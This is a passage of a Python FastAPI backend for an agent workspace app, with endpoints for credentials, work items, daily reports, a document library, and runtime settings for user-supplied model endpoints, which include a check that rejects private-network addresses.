            org_id=str((principal or {}).get("org_ids", [""])[0] if (principal or {}).get("org_ids") else ""),
            provider=payload.provider, purpose=payload.purpose,
            allowed_actions=payload.allowed_actions,
            allowed_targets=payload.allowed_targets,
            secret_id=payload.secret_id, expires_at=expires)
    except SecretError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": ref.to_public()}


@app.get("/api/credentials")
async def credentials_list(request: Request):
    """列出当前主体可管理的凭据元数据。不含任何明文。"""
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    subject = str((principal or {}).get("subject") or "").strip() or "local-owner"
    store, error = _credential_store_or_error()
    if error:
        return error
    rows = store.list(subject=subject)
    return {"ok": True, "data": {"items": rows, "total": len(rows)}}


@app.post("/api/credentials/revoke")
async def credentials_revoke(request: Request, payload: CredentialRef):
    """撤销一个凭据：立即失效并抹掉密文。"""
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    subject = str((principal or {}).get("subject") or "").strip() or "local-owner"
    store, error = _credential_store_or_error()
    if error:
        return error
    from zale.credentials import SecretError
    try:
        record = store.revoke(payload.secret_id, subject=subject)
    except SecretError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": record}


@app.get("/api/work/identity")
async def work_identity(request: Request, org: str = "", subject: str = ""):
    """EH-11：右栏「Agent 身份」的事实源。

    会话标题只是会话标题；员工名从这里取稳定 Employee/Position 投影。
    模型是否配置、运行是否在进行、员工是否暂停是三个独立事实，不合并成一个绿点。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    result = work_dispatch("agent_identity", {"org_id": org, "subject": subject},
                           principal=principal)
    if isinstance(result, dict) and result.get("ok"):
        data = result.get("data") or {}
        data["runtime"] = _runtime_facts(request)
        result["data"] = data
    return result


def _runtime_facts(request: Request) -> dict:
    """模型配置与运行位置的真实事实（与员工任职状态分开呈现）。"""
    configured = bool(API_KEY)
    local = not _is_exposed_bind(
        (request.scope.get("server") or (None, None))[0]
        if isinstance(request.scope.get("server"), (tuple, list))
        else None)
    return {
        # 服务端是否自带模型配置；false 表示纯 BYOK，用户须自己填 key
        "model_configured": configured,
        "allow_server_key": bool(ALLOW_SERVER_KEY and API_KEY),
        "location": "local" if local else "remote",
        "unknown": [] if configured else ["model_credential"],
    }


@app.get("/api/work/view")
async def work_view(request: Request, tenant: str, owner: str, org: str = ""):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("work_view", {"tenant": tenant, "owner": owner, "org_id": org},
                         principal=principal)


@app.get("/api/work/item")
async def work_item(request: Request, task_id: int):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("get_work_item", {"task_id": task_id}, principal=principal)


@app.get("/api/work/evidence")
async def work_evidence(request: Request, task_id: int):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("view_evidence", {"task_id": task_id}, principal=principal)


@app.get("/api/work/approvals")
async def work_approvals(request: Request, org: str):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("approvals_view", {"org_id": org}, principal=principal)


@app.get("/api/work/cost")
async def work_cost(request: Request, org: str = "", space: str = "", principal: str = ""):
    session_principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("view_cost", {"org_id": org, "space_id": space,
                                       "principal_id": principal},
                         principal=session_principal)


@app.get("/api/work/health")
async def work_health(request: Request, org: str = ""):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("view_health", {"org_id": org}, principal=principal)


@app.get("/api/work/skills")
async def work_skills(request: Request, org: str = "", space: str = "",
                      tenant: str = "", owner: str = "", legacy: bool = False):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("skills_view", {"org_id": org, "space_id": space,
        "tenant": tenant, "owner": owner, "legacy": legacy}, principal=principal)


@app.get("/api/work/knowledge")
async def work_knowledge(request: Request, space: str, subject: str,
                         owner_scope: str = "", include_private: bool = False):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    # R01：hosted 模式 owner_scope/include_private 不再作为可见性依据，
    # 可见集从受信 Principal 派生（WorkApi.search_knowledge 处理）
    return work_dispatch("search_knowledge", {"space_id": space, "subject": subject,
                                              "owner_scope": owner_scope,
                                              "include_private": include_private},
                         principal=principal)


@app.post("/api/work/op")
async def work_op(req: WorkOpRequest, request: Request):
    if req.op in _CONNECTOR_OPS:
        return await _connector_call(request, req.op, req.params)
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    if getattr(request.state, "workspace_principal", None):
        if req.op in {"start_run", "submit_approval", "set_budget_limit"}:
            return JSONResponse(status_code=403, content={"ok": False, "reason_code": "workspace_use_delegation"})
        if req.op == "create_work_item":
            acceptance = req.params.get("acceptance")
            if not isinstance(acceptance, list) or not acceptance or any(
                not isinstance(item, dict) or item.get("kind") != "qa" for item in acceptance
            ):
                return JSONResponse(status_code=400, content={"ok": False, "reason_code": "workspace_requires_qa_acceptance"})
            req.params = {**req.params, "workflow_kind": "delegated_delivery", "action": "answer",
                          "chat_id": "", "source_refs": []}
    if req.op == "learning_action":
        return await asyncio.to_thread(work_dispatch,req.op,req.params or {},principal=principal)
    return work_dispatch(req.op, req.params or {}, principal=principal)


# ─── DE-43 组织视图：org/position/goal/task/run/artifact 引用与 reason/next_action ───
# 只读投影走同一 zale.api 契约层（org_view 复用 WorkApi 的唯一展示态映射，
# 不在 Web 层生成第二份状态）；数据库未配置时同样给可读降级信封。

@app.get("/api/work/org")
async def work_org_view(request: Request, org: str = ""):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    if not org.strip():
        return {
            "ok": False, "data": {"detail": {"org": org}},
            "reason_code": "org_id_required", "retryable": False,
            "next_action": "pass_org_id", "evidence_refs": [],
        }
    try:
        api = _get_work_api()
    except _WorkUnavailable as exc:
        return {
            "ok": False,
            "data": {"detail": {"error": exc.detail} if exc.detail else {}},
            "reason_code": exc.code,
            "retryable": False,
            "next_action": "configure_evo_harness_database_url",
            "evidence_refs": [],
        }
    from zale.__main__ import org_view
    result = org_view(api, org_id=org, principal=principal)
    if getattr(getattr(request, "state", None), "workspace_principal", None) \
            and isinstance(result, dict) and result.get("ok"):
        _name_workspace_members(api, (result.get("data") or {}).get("memberships"))
    return result


def _name_workspace_members(api, memberships) -> None:
    """工作区的人类成员在成员表里只有内部 subject；补上账号用户名，界面才不必把 ID 当名字显示。"""
    from sqlalchemy import select
    from zale.organization.access import Account

    if not isinstance(memberships, list):
        return
    pending = [row for row in memberships
               if isinstance(row, dict) and row.get("principal_kind") == "human"
               and not row.get("display_name")]
    if not pending:
        return
    subjects = [str(row.get("principal_id") or "") for row in pending]
    try:
        with api._session() as db:
            names = {str(row.subject): str(row.username) for row in db.scalars(
                select(Account).where(Account.subject.in_(subjects)))}
    except Exception:  # noqa: BLE001
        return
    for row in pending:
        name = names.get(str(row.get("principal_id") or ""))
        if name:
            row["display_name"] = name


@app.get("/")
async def index():
    return FileResponse(ROOT / "frontend" / "index.html")


# 前端静态资源：字体（Geist Variable / Noto Sans SC Variable 的 woff2 分片）
# 与 css。Linger 把这两套可变字体打包进构建产物（@fontsource-variable/geist、
# @fontsource-variable/noto-sans-sc），Zale 直接沿用同一批文件，
# 否则中文会回落到系统字体，与 Linger 的字形和字宽对不上。
_FRONTEND_ASSETS = ROOT / "frontend" / "assets"


@app.get("/assets/{asset_path:path}", include_in_schema=False)
async def frontend_asset(asset_path: str):
    target = (_FRONTEND_ASSETS / asset_path).resolve()
    try:
        target.relative_to(_FRONTEND_ASSETS.resolve())
    except ValueError:
        raise HTTPException(status_code=404, detail="asset_not_found") from None
    if not target.is_file():
        raise HTTPException(status_code=404, detail="asset_not_found")
    return FileResponse(target)


WORKSPACE_MANAGED = bool(env_get("ZALE_WORKSPACE_ORIGIN", "").strip())
if WORKSPACE_MANAGED:
    if PUBLIC_DEMO:
        raise RuntimeError("Managed workspace and public demo must use separate instances")
    from server.workspace import install
    install(app, _get_work_api, ROOT / "frontend")


# ---------------------------------------------------------------------------
# 飞书日报（只读）：工作台"日报"视图的数据源。
# feishu-daily-agent 是独立子服务（自带 SQLite）；这里以只读方式取最新一份
# 日报做展示，不做任何写入。DB 不存在或被锁时安静降级，绝不影响主服务。
# ---------------------------------------------------------------------------
_FEISHU_DAILY_DB = ROOT / "feishu-daily-agent" / "data" / "agent.db"
_DAILY_SECTION_LIMIT = 8  # 每节最多带出的条数，防止响应膨胀


def _clip_daily_section(items, limit=_DAILY_SECTION_LIMIT):
    items = [item for item in items if isinstance(item, dict)] if isinstance(items, list) else []
    return {"total": len(items), "items": items[:limit]}


def _daily_count(value):
    try:
        return max(1, int(value or 1))
    except (TypeError, ValueError, OverflowError):
        return 1


def _unique_by(items, key, fallback=""):
    """按 key 归一后去重，返回 (唯一项列表, 原条数)。

    飞书同一句话会被反复采集（同一问题几十条同文），直接 len() 会把
    "今天有 866 条待批"报成事实，实际只有几个不同问题。日报要给的是
    "有几件事要处理"，不是"采集了多少行"。
    """
    seen, unique = set(), []
    for item in items:
        if not isinstance(item, dict):
            continue
        raw = str(item.get(key) or fallback or "").strip()
        room = str(item.get("chat_id") or "")
        channel = str(item.get("sender") or "")
        norm = " ".join(raw.split()).lower()
        if not norm:
            norm = f"{channel}:{room}"
        if norm in seen:
            continue
        seen.add(norm)
        unique.append(item)
    return unique, len(items)



# ---------------------------------------------------------------------------
# 日报按期查询（P0-5）
#
# Linger 的日报是 Wiki Timeline 上的 Daily/Weekly 周期报告，不是一个"最新一份"
# 的单页投影：
#   - 列表 GET /v0/tenants/{tenantId}/memory?kind=daily&limit&cursor
#     （contracts/openapi/teamhub-public/teamhub-api.openapi.yaml:2384-2413）
#   - 卡片 wiki-daily-card.tsx L135-179：meta 日期 / summary / Highlights 2 / Next 1
#   - 时间范围只有 Day / Week 两档（wiki-knowledge-graph.tsx:126）
#   - 周报起点取周一，区间 start..start+6（wiki-period-reports.ts:22,85-91）
#   - 列表不带正文，正文再取一次（memory-browser.ts:61-64）
#
# Zale 的数据源是飞书子服务 SQLite 的 daily_reports 表（只读）。
# 这里保留 /api/daily/latest 兼容，另加：
#   GET /api/daily/days?limit=  -> 按 logical_date 倒序的日期列表（无 sections 明细）
#   GET /api/daily?date=        -> 指定日期的一份日报（date 空则最新）
# ---------------------------------------------------------------------------

_DAILY_LIST_LIMIT = 365


def _daily_conn():
    """只读打开日报库；文件不存在返回 None（安静降级，不影响主服务）。"""
    if not _FEISHU_DAILY_DB.is_file():
        return None
    try:
        conn = sqlite3.connect(f"file:{_FEISHU_DAILY_DB}?mode=ro", uri=True)
        conn.row_factory = sqlite3.Row
        return conn
    except sqlite3.Error:
        return None


def _daily_counts(content_json: str) -> dict:
    """从 content_json 取计数摘要（与 /api/daily/latest 的 summary 同源）。"""
    try:
        content = json.loads(content_json or "{}")
    except (TypeError, ValueError):
        return {}
    summary = content.get("summary")
    if isinstance(summary, dict):
        return summary
    counts = {}
    for key in ("tasks", "pending_replies", "sent_replies",
                "experience_changes", "gaps"):
        value = content.get(key)
        counts[key] = len(value) if isinstance(value, list) else 0
    return counts


def _daily_sections(content: dict) -> dict:
    """把 content_json 的五个活动节整理成 {key: {total, items}}。

    daily_reports.content_json 把各节放在**顶层**（tasks / pending_replies /
    sent_replies / experience_changes / gaps，值都是 list），并没有 sections
    包装；这里对嵌套写法也兼容，避免上游改结构时整页变空。
    """
    nested = content.get("sections") if isinstance(content.get("sections"), dict) else {}
    out = {}
    for key in ("tasks", "pending_replies", "sent_replies",
                "experience_changes", "gaps"):
        node = content.get(key)
        if isinstance(node, dict):
            node = node.get("items")
        if node is None:
            wrapped = nested.get(key)
            if isinstance(wrapped, dict):
                node = wrapped.get("items")
            elif isinstance(wrapped, list):
                node = wrapped
        out[key] = _clip_daily_section(node if isinstance(node, list) else None)
    return out


@app.get("/api/daily/days")
async def daily_days(limit: int = 90):
    """按日期倒序列出日报（对应 Linger 的 memory 列表：只给日期与计数）。"""
    conn = _daily_conn()
    if conn is None:
        return {"ok": False, "reason_code": "feishu_daily_db_missing", "data": None}
    try:
        rows = conn.execute(
            "select logical_date, status, created_at, delivered_at, content_json "
            "from daily_reports order by logical_date desc limit ?",
            (max(1, min(int(limit or 90), _DAILY_LIST_LIMIT)),),
        ).fetchall()
    except sqlite3.Error:
        return {"ok": False, "reason_code": "read_failed", "data": None}
    finally:
        conn.close()
    items = [
        {
            "date": row["logical_date"] or "",
            "status": row["status"] or "",
            "created_at": row["created_at"] or "",
            "delivered_at": row["delivered_at"] or "",
            "counts": _daily_counts(row["content_json"]),
        }
        for row in rows
    ]
    return {"ok": True, "data": {"items": items, "total": len(items)}}


@app.get("/api/daily")
async def daily_by_date(date: str = ""):
    """按日期取一份日报；date 为空等价于 latest（兼容旧调用）。"""
    conn = _daily_conn()
    if conn is None:
        return {"available": False, "reason": "feishu_daily_db_missing"}
    try:
        wanted = (date or "").strip()
        if wanted:
            row = conn.execute(
                "select * from daily_reports where logical_date=? "
                "order by id desc limit 1",
                (wanted,),
            ).fetchone()
        else:
            row = conn.execute(
                "select * from daily_reports order by id desc limit 1").fetchone()
    except sqlite3.Error:
        return {"available": False, "reason": "read_failed"}
    finally:
        conn.close()
    if row is None:
        return {"available": False, "reason": "no_reports", "date": wanted}
    content = {}
    try:
        content = json.loads(row["content_json"] or "{}")
    except (TypeError, ValueError):
        content = {}
    return {
        "available": True,
        "report": {
            "logical_date": row["logical_date"] or "",
            "status": row["status"] or "",
            "delivered_at": row["delivered_at"] or "",
            "created_at": row["created_at"] or "",
            "timezone": row["timezone"] or "",
            "summary": _daily_counts(row["content_json"]),
            "sections": _daily_sections(content),
        },
    }

@app.get("/api/daily/latest")
async def daily_latest():
    db_path = _FEISHU_DAILY_DB
    if not db_path.exists():
        return {"available": False, "reason": "feishu_daily_db_missing"}
    try:
        con = sqlite3.connect(db_path.resolve().as_uri() + "?mode=ro", uri=True, timeout=0.25)
        con.row_factory = sqlite3.Row
        try:
            row = con.execute(
                "select logical_date, status, delivered_at, created_at, content_json"
                " from daily_reports order by id desc limit 1"
            ).fetchone()
        finally:
            con.close()
    except sqlite3.Error:
        return {"available": False, "reason": "read_failed"}
    if row is None:
        return {"available": False, "reason": "no_reports"}
    try:
        content = json.loads(row["content_json"] or "{}")
    except (ValueError, TypeError):
        return {"available": False, "reason": "invalid_report_content"}
    if not isinstance(content, dict):
        return {"available": False, "reason": "invalid_report_content"}
    sections = {
        key: _clip_daily_section(content.get(key))
        for key in ("tasks", "pending_replies", "sent_replies",
                    "experience_changes", "gaps")
    }
    # ── 计数口径（2026-11-22 修）：飞书会把同一句话反复采集，
    # 直接把行数当"待办/待批"会虚报成 866 条。这里改成：
    #   total        = 去重后的事件数（用户看到的"有几件事"）
    #   raw_total    = 采集行数（排查用，界面上不当作待办数）
    #   pending_count/shadow_count = 去重后的待批 / 影子数
    for key, dedup_key in (("tasks", "title"), ("pending_replies", "question"),
                           ("sent_replies", "question"),
                           ("experience_changes", "experience_id"),
                           ("gaps", None)):
        raw_items = _clip_daily_section(content.get(key), limit=None)["items"]
        if key == "gaps":
            # 采集异常按 (会话, 状态, 是否撤权) 归并
            buckets = {}
            for item in raw_items:
                sig = (str(item.get("chat_id") or ""), str(item.get("status") or ""),
                       bool(item.get("revoked")), str(item.get("error") or "")[:80])
                buckets[sig] = buckets.get(sig, 0) + _daily_count(item.get("count"))
            unique = [{"count": n} for n in buckets.values()]
        else:
            unique, _ = _unique_by(raw_items, dedup_key or "title")
        sections[key]["raw_total"] = len(raw_items)
        sections[key]["total"] = len(unique)
        if key in ("tasks", "pending_replies", "sent_replies", "experience_changes", "gaps"):
            sections[key]["items"] = unique[:_DAILY_SECTION_LIMIT]
    pending_items = sections["pending_replies"]["items"]
    sections["pending_replies"]["pending_count"] = sum(
        1 for item in pending_items if not item.get("shadow"))
    sections["pending_replies"]["shadow_count"] = sum(
        1 for item in pending_items if item.get("shadow"))
    sections["gaps"]["item_count"] = sum(
        _daily_count(item.get("count")) for item in sections["gaps"]["items"])
    return {
        "available": True,
        "report": {
            "logical_date": row["logical_date"],
            "status": row["status"],
            "delivered_at": row["delivered_at"],
            "created_at": row["created_at"],
            "summary": content.get("summary") if isinstance(content.get("summary"), dict) else {},
            "sections": sections,
        },
    }


def _docs_session():
    """资料库用自己的 Application 会话。

    契约测试跑在隔离 HOME（无库）下，_get_work_api() 会抛 _WorkUnavailable；
    文档接口不该因此整体不可用，所以优先复用 work api，拿不到就按同一
    database_url 自建一个 Application（这是纯本地表，不依赖任务/组织数据）。
    """
    try:
        api = _get_work_api()
        return api._app.transaction()
    except _WorkUnavailable:
        pass
    from zale.application import Application
    from zale.config import resolve_config
    config = resolve_config()
    url = getattr(config, "database_url", "") or ""
    if not url:
        raise _WorkUnavailable("database_not_configured")
    app_ = Application.open(url)
    return app_.transaction()


@app.get("/api/docs")
async def docs_list(request: Request, org: str = "", space: str = "", limit: int = 50):
    """资料库：人写文档的读写接口。

    与 channel_documents（授权导入的渠道文档）分开：这里是用户在工作台里
    自己新建/编辑的 Markdown，和渠道导入互不影响。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.user_docs import list_documents, DocumentError
    try:
        with _docs_session() as session:
            items = list_documents(session, org_id=org.strip(), space_id=space.strip(),
                                   limit=max(1, min(int(limit or 50), 200)), principal=principal)
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": {"items": items, "total": len(items)}}


class DocTreeAction(BaseModel):
    """Library tree action: create a folder, move a node, or rename it."""
    action: str = ""          # create_folder | move | rename
    doc_id: str = ""
    parent_id: str = ""
    title: str = ""
    org_id: str = ""
    space_id: str = ""
    actor: str = ""


@app.get("/api/docs/tree")
async def docs_tree(request: Request, org: str = "", space: str = "", limit: int = 2000):
    """The whole library as a tree (folders nest, documents are leaves).

    A node whose parent is missing is promoted to the root, so deleting a
    folder can never make a document unreachable.
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.user_docs import document_tree, DocumentError
    try:
        with _docs_session() as session:
            tree = document_tree(session, org_id=org.strip(), space_id=space.strip(),
                                 limit=max(1, min(int(limit or 2000), 5000)), principal=principal)
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": tree}


@app.post("/api/docs/tree")
async def docs_tree_action(request: Request, payload: DocTreeAction):
    """Create a folder, move a node, or rename one.

    Cycles are rejected: moving a folder into its own descendant would detach
    the whole subtree from the library.
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.user_docs import (
        DocumentError, create_folder, move_document, rename_document)
    action = (payload.action or "").strip()
    try:
        with _docs_session() as session:
            if action == "create_folder":
                data = create_folder(
                    session, parent_id=payload.parent_id.strip(),
                    title=payload.title, org_id=payload.org_id.strip(),
                    space_id=payload.space_id.strip(), actor=payload.actor.strip(), principal=principal)
            elif action == "move":
                data = move_document(
                    session, doc_id=payload.doc_id.strip(),
                    parent_id=payload.parent_id.strip(), actor=payload.actor.strip(), principal=principal)
            elif action == "rename":
                data = rename_document(
                    session, doc_id=payload.doc_id.strip(),
                    title=payload.title, actor=payload.actor.strip(), principal=principal)
            else:
                return {"ok": False, "reason_code": "unknown_action", "data": None}
    except DocumentError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": data}


class AgentInstructionsWrite(BaseModel):
    text: str = ""


def _instructions_unset_placeholder() -> str:
    """没有指令时与 Linger 一致的占位（agent-instruction-text.ts instructionsUnset）。"""
    return "还没有设置指令。第一次对话后会自动写入。"


@app.get("/api/agent/instructions")
async def agent_instructions_get(request: Request):
    """读这个主体的 Agent 指令（对应 Linger Agent 详情页的「指令」）。"""
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.agent_instructions import read_instructions

    subject = _agent_instructions_subject(principal)
    try:
        with _docs_session() as session:
            text = read_instructions(session, subject=subject)
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": {"text": text, "placeholder": _instructions_unset_placeholder(),
                                 "max_length": 20000}}


@app.post("/api/agent/instructions")
async def agent_instructions_save(request: Request, payload: AgentInstructionsWrite):
    """写 Agent 指令：下一轮对话起生效（Agent 配置指纹含指令散列）。"""
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.agent_instructions import InstructionsError, write_instructions

    subject = _agent_instructions_subject(principal)
    try:
        with _docs_session() as session:
            text = write_instructions(session, subject=subject, text=payload.text)
    except InstructionsError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {"ok": True, "data": {"text": text}}


class AgentRuntimeWrite(BaseModel):
    model: str = ""
    effort: str = ""
    # BYOK：用户自带的 OpenAI 兼容端点。base_url 省略 = 这次不动端点。
    base_url: str | None = None
    api_key: str = Field(default="", max_length=8192)
    clear_key: bool = False


def _runtime_defaults() -> dict:
    """服务端默认 Runtime（宿主 .env 的 MODEL）；空串表示沿用宿主默认。"""
    return {"model": MODEL, "effort": ""}


@app.get("/api/agent/runtime")
async def agent_runtime_get(request: Request):
    """读这个主体的 Runtime 偏好（模型 / 思考强度 / BYOK 端点）。

    对应 Linger 的 Runtime 设置与模型页 BYOK：API 密钥只回掩码与是否已存，
    明文永不出服务端。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.agent_runtime import read_preference

    subject = _agent_instructions_subject(principal)
    defaults = _runtime_defaults()
    try:
        with _docs_session() as session:
            pref = read_preference(session, subject=subject)
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return {
        "ok": True,
        "data": {
            "model": pref["model"] or defaults["model"],
            "effort": pref["effort"] or defaults["effort"],
            "base_url": pref["base_url"],
            "overridden": {"model": bool(pref["model"]), "effort": bool(pref["effort"]),
                           "base_url": bool(pref["base_url"])},
            "defaults": defaults,
            "efforts": [level for level in REASONING_EFFORT_LEVELS],
            "byok": byok_state(principal),
        },
    }


@app.post("/api/agent/runtime")
async def agent_runtime_save(request: Request, payload: AgentRuntimeWrite):
    """写 Runtime 偏好：下一轮对话起生效（个人对话按主体取用）。

    BYOK 的 API 密钥走加密库（provider="byok"）；``api_key`` 留空表示沿用已存的
    密钥，``clear_key=true`` 表示删掉。端点本身进 KV 偏好，因此下一轮
    ``personal_chat_config`` 会把对话指到用户自己的网关。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    from zale.work.agent_runtime import (
        RuntimePreferenceError,
        write_preference,
    )

    subject = _agent_instructions_subject(principal)
    api_key = (payload.api_key or "").strip()
    if payload.clear_key and api_key:
        return {"ok": False, "reason_code": "runtime_key_ambiguous", "data": None}
    if payload.base_url:
        rejection = _byok_url_rejected(payload.base_url.strip())
        if rejection:
            return {"ok": False, "reason_code": rejection, "data": None}
    try:
        with _docs_session() as session:
            pref = write_preference(
                session, subject=subject, model=payload.model, effort=payload.effort,
                base_url=payload.base_url,
            )
    except RuntimePreferenceError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    except _WorkUnavailable as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    if api_key or payload.clear_key:
        saved = _byok_save_key(principal, api_key, clear=payload.clear_key)
        if saved is not None:
            return saved
    defaults = _runtime_defaults()
    return {
        "ok": True,
        "data": {
            "model": pref["model"] or defaults["model"],
            "effort": pref["effort"] or defaults["effort"],
            "base_url": pref["base_url"],
            "overridden": {"model": bool(pref["model"]), "effort": bool(pref["effort"]),
                           "base_url": bool(pref["base_url"])},
            "defaults": defaults,
            "byok": byok_state(principal),
        },
    }


def _byok_save_key(principal, api_key: str, *, clear: bool):
    """存/删 BYOK 密钥。成功返回 None（继续走正常响应），失败返回错误响应。"""
    from zale.credentials import SecretError
    from zale.work.agent_runtime import BYOK_PROVIDER

    store, error = _credential_store_or_error()
    if error:
        return error
    subject = _agent_instructions_subject(principal)
    previous_id, _old = read_byok_credential(principal)
    if clear:
        if previous_id:
            try:
                store.revoke(previous_id, subject=subject)
            except SecretError as exc:
                return {"ok": False, "reason_code": exc.code, "data": None}
        return None
    try:
        store.put(value=api_key, subject=subject, provider=BYOK_PROVIDER,
                  purpose="byok", secret_id=previous_id or "")
    except SecretError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    return None


_MODEL_CATALOG_TTL_SECONDS = 300.0
_model_catalog_cache: dict = {"at": 0.0, "data": None}


def _normalize_model_entry(raw: dict) -> dict:
    """把网关 /v1/models 的一项归一成前端需要的形状；缺字段如实留空。"""
    model_id = str(raw.get("id") or "").strip()
    efforts: list[str] = []
    reasoning = raw.get("reasoning")
    if isinstance(reasoning, dict):
        for item in reasoning.get("efforts") or []:
            value = str((item or {}).get("id") or "").strip() if isinstance(item, dict) else ""
            if value:
                efforts.append(value)
        default_effort = str(reasoning.get("default") or "").strip()
    else:
        default_effort = ""
    return {
        "id": model_id,
        "name": str(raw.get("name") or "").strip() or model_id,
        "context_window": int(raw.get("context_window") or 0),
        "efforts": efforts,
        "default_effort": default_effort,
    }


def _byok_url_rejected(url: str, *, require_resolved: bool = False) -> str:
    """BYOK 端点由用户填写，服务端会主动去请求它 —— 必须挡住内网地址。

    这台服务器是公网可达的，放任 ``base_url=http://169.254.169.254/...`` 就是
    一个 SSRF。规则：只允许公网 http(s)；loopback / 私网 / 链路本地 / 组播
    一律拒绝并回 ``runtime_base_url_private``，前端如实提示。

    ``require_resolved`` 区分两个时机：保存偏好时只挡字面量（DNS 抖动不该拦住
    "先把端点存下来"）；真正要发请求时（测连通、列模型）要求域名能解析，
    解析失败回 ``runtime_base_url_unresolved``、解析到内网回
    ``runtime_base_url_private``——请求前一定校验，DNS rebinding 也进不来。
    """
    try:
        host = (urllib.parse.urlsplit(url).hostname or "").strip().lower()
    except ValueError:
        return "runtime_base_url_invalid"
    if not host:
        return "runtime_base_url_invalid"
    # 桌面端/自托管部署里网关就跑在本机，此时私网地址是合法的。
    # 只有公网服务器才需要挡；由运维显式打开。
    if env_get("ZALE_BYOK_ALLOW_PRIVATE") == "1":
        return ""
    if host in {"localhost", "localhost.localdomain"} or host.endswith(".localhost"):
        return "runtime_base_url_private"
    try:
        addresses = {ipaddress.ip_address(host)}
    except ValueError:
        try:
            addresses = {ipaddress.ip_address(info[4][0])
                         for info in socket.getaddrinfo(host, None)}
        except OSError:
            # 保存阶段不解析：域名暂时解析不到不该让用户存不下端点。
            # 真正请求前（require_resolved=True）才如实报未解析。
            return "runtime_base_url_unresolved" if require_resolved else ""
    for address in addresses:
        if (address.is_private or address.is_loopback or address.is_link_local
                or address.is_multicast or address.is_reserved or address.is_unspecified):
            return "runtime_base_url_private"
    return ""


def _fetch_model_catalog(base: str | None = None, key: str | None = None) -> dict:
    """从 OpenAI 兼容网关拉模型清单；失败如实上报，不抛 500。

    ``base``/``key`` 为空时用宿主 .env 的网关（Linger 的「本机模型」）；
    传了就是 BYOK 端点（用户自己的网关）。
    """
    import urllib.error
    import urllib.request

    now = time.time()
    base = (base or API_BASE or "").strip()
    key = key or API_KEY
    cached = _model_catalog_cache.get("data")
    same_source = _model_catalog_cache.get("base") == base
    if (same_source and cached is not None
            and now - float(_model_catalog_cache.get("at") or 0) < _MODEL_CATALOG_TTL_SECONDS):
        return cached
    if not base:
        return {"ok": False, "reason_code": "model_catalog_unavailable", "models": []}
    url = base.rstrip("/") + "/models"
    headers = {"Accept": "application/json"}
    if key:
        headers["Authorization"] = f"Bearer {key}"
    try:
        request = urllib.request.Request(url, headers=headers, method="GET")
        with urllib.request.urlopen(request, timeout=5) as response:  # noqa: S310 — 配置内的可信网关
            body = response.read().decode("utf-8", "replace")
        payload = json.loads(body)
    except (urllib.error.URLError, TimeoutError, OSError, ValueError):
        return {"ok": False, "reason_code": "model_catalog_unavailable", "models": []}
    rows = payload.get("data") if isinstance(payload, dict) else None
    if not isinstance(rows, list):
        return {"ok": False, "reason_code": "model_catalog_unavailable", "models": []}
    models = [
        _normalize_model_entry(row) for row in rows if isinstance(row, dict)
    ]
    models = [item for item in models if item["id"]]
    models.sort(key=lambda item: (item["id"] != MODEL, item["id"]))
    result = {"ok": True, "models": models}
    _model_catalog_cache["at"] = now
    _model_catalog_cache["data"] = result
    _model_catalog_cache["base"] = base
    return result


@app.get("/api/agent/runtime/models")
async def agent_runtime_models(request: Request):
    """可选模型清单（供 Runtime 设置里的模型下拉）；网关不可达时如实返回原因码。

    配了 BYOK 端点就列用户自己网关的模型，否则列宿主网关的。
    """
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    preference = read_runtime_preference(principal)
    byok_base = str(preference.get("base_url") or "").strip()
    byok_key = ""
    byok_rejected = ""
    if byok_base:
        # 保存时只校验了字面量；这里是真要发请求，解析后再校验一次（SSRF 纵深）。
        byok_rejected = _byok_url_rejected(byok_base, require_resolved=True)
        if byok_rejected:
            byok_base = ""
        else:
            _secret_id, byok_key = read_byok_credential(principal)
    catalog = _fetch_model_catalog(byok_base or None, byok_key or None)
    source = "byok" if (byok_base and byok_key) else "server"
    if not catalog.get("ok"):
        payload = {"models": [], "source": source}
        if byok_rejected:
            # 端点配了但不可用：说明原因，别让用户以为模型清单本来就是空的。
            payload["byok_rejected"] = byok_rejected
        return {"ok": False, "reason_code": catalog["reason_code"], "data": payload}
    return {
        "ok": True,
